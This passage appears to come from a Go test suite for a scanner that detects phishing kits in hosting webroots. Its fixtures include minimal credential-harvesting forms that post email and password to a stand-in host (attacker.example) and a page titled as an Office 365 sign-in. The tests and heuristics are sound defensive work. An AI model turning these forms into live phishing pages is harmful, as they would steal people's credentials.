	if len(findings) != 0 {
		t.Errorf("missing dir should return no findings, got %d", len(findings))
	}
}

func TestScanForPhishingSuppressedPath(t *testing.T) {
	root := t.TempDir()
	_ = os.WriteFile(filepath.Join(root, "verify.html"), []byte(officePhishHTML+strings.Repeat(" ", 3500)), 0600)

	cfg := &config.Config{}
	cfg.Suppressions.IgnorePaths = []string{"*.html"}
	var findings []alert.Finding
	scanForPhishing(context.Background(), root, 3, "alice", cfg, &findings)
	for _, f := range findings {
		if f.Check == "phishing_page" {
			t.Errorf("suppressed path should not yield phishing_page finding: %+v", f)
		}
	}
}

func TestScanForPhishingContextCancelled(t *testing.T) {
	root := t.TempDir()
	_ = os.WriteFile(filepath.Join(root, "verify.html"), []byte(officePhishHTML+strings.Repeat(" ", 3500)), 0600)

	ctx, cancel := context.WithCancel(context.Background())
	cancel() // cancel before scanning

	cfg := &config.Config{}
	var findings []alert.Finding
	scanForPhishing(ctx, root, 3, "alice", cfg, &findings)
	if len(findings) != 0 {
		t.Errorf("cancelled context should yield 0 findings, got %d", len(findings))
	}
}

// A lone kit folder inside a dependency tree is the same anomaly as one
// anywhere else in the doc root.
func TestScanForPhishingFlagsKitDirectoryInsideVendor(t *testing.T) {
	root := t.TempDir()
	kit := filepath.Join(root, "vendor", "SecureDocShare")
	if err := os.MkdirAll(kit, 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(kit, "index.html"), []byte(officePhishHTML+strings.Repeat(" ", 3500)), 0600); err != nil {
		t.Fatal(err)
	}
	var findings []alert.Finding
	scanForPhishing(context.Background(), root, 3, "alice", &config.Config{}, &findings)
	if !hasPhishingCheck(findings, "phishing_directory") {
		t.Errorf("kit directory under vendor not detected: %+v", findings)
	}
}

// --- quickPhishingCheck content-shape requirements --------------------
//
// Real-world production false positive: a developer's tutorial dump
// under a customer account's webroot shipped a login.html that posted
// to its own page, hardcoded fake
// "user1/user2/user3" + "pass1/pass2/pass3" credentials in JavaScript,
// and carried no brand impersonation. quickPhishingCheck used to flag
// any HTML with `<form>` plus the words "email" or "password" -- which
// matched every contact form, password-reset stub, and tutorial in
// existence. The directory-anomaly heuristic propagated that as a
// phishing_directory finding.
//
// Tightening: a credential-collection input is necessary but not
// sufficient. The page must also exfiltrate (external form action),
// look like a kit (self-contained inline-styled body), or impersonate
// a known brand. None of those are true for the tutorial; all are
// true for real phishing kits.

func TestQuickPhishingCheckRejectsTutorialLogin(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "login.html")
	// Shape mirrors the production tutorial login.html: trivial
	// credential form, no brand, no external action, no inline
	// styling. Hardcoded fake creds in JS + comment about insecurity.
	content := `<html><head></head><body>
<script type="text/javascript">
var unArray = ["user1","user2","user3"];
var pwArray = ["pass1","pass2","pass3"];
function validate() { /* hopelessly insecure -- do not use for anything serious */ }
</script>
<form name="myform">
<p>ENTER USER NAME <input type="text" name="username">
ENTER PASSWORD <input type="password" name="pword">
<input type="button" value="Check In" onclick="validate()">
</p>
</form>
</body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if quickPhishingCheck(context.Background(), path) {
		t.Error("tutorial login (no brand, no external action, no inline styling) must not match")
	}
}

func TestQuickPhishingCheckAcceptsExternalFormAction(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "verify.html")
	content := `<html><body><form action="https://attacker.example/collect.php"><input type="email" name="email"><input type="password" name="password"></form></body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if !quickPhishingCheck(context.Background(), path) {
		t.Error("credential form posting to external host must match")
	}
}

func TestQuickPhishingCheckAcceptsHTMLAttributeVariants(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "verify.html")
	content := `<html><body>
<form action = "https://attacker.example/collect.php">
<input TYPE = email NAME = login>
<input type = password name = pass>
</form>
</body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if !quickPhishingCheck(context.Background(), path) {
		t.Error("credential form with spaced/unquoted attributes posting external must match")
	}
}

func TestQuickPhishingCheckAcceptsLaterExternalForm(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "verify.html")
	content := `<html><body>
<form action="/preview"><input type="text" name="query"></form>
<form action="https://attacker.example/collect"><input type="email" name="email"><input type="password" name="password"></form>
</body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if !quickPhishingCheck(context.Background(), path) {
		t.Error("credential page with later external form must match")
	}
}

func TestQuickPhishingCheckAcceptsBrandImpersonation(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "office.html")
	content := `<html><head><title>Sign in to Office 365</title></head><body><form><input type="email" name="email"><input type="password" name="password"></form></body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if !quickPhishingCheck(context.Background(), path) {
		t.Error("credential form on Office 365-titled page must match")
	}
}

func TestQuickPhishingCheckAcceptsSelfContainedKit(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "kit.html")
	content := `<html><head><style>body{font-family:Arial}</style></head><body><form><input type="email" name="email"><input type="password" name="password"></form></body></html>`
	_ = os.WriteFile(path, []byte(content), 0600)
	if !quickPhishingCheck(context.Background(), path) {
		t.Error("self-contained inline-styled credential page must match")
	}
}
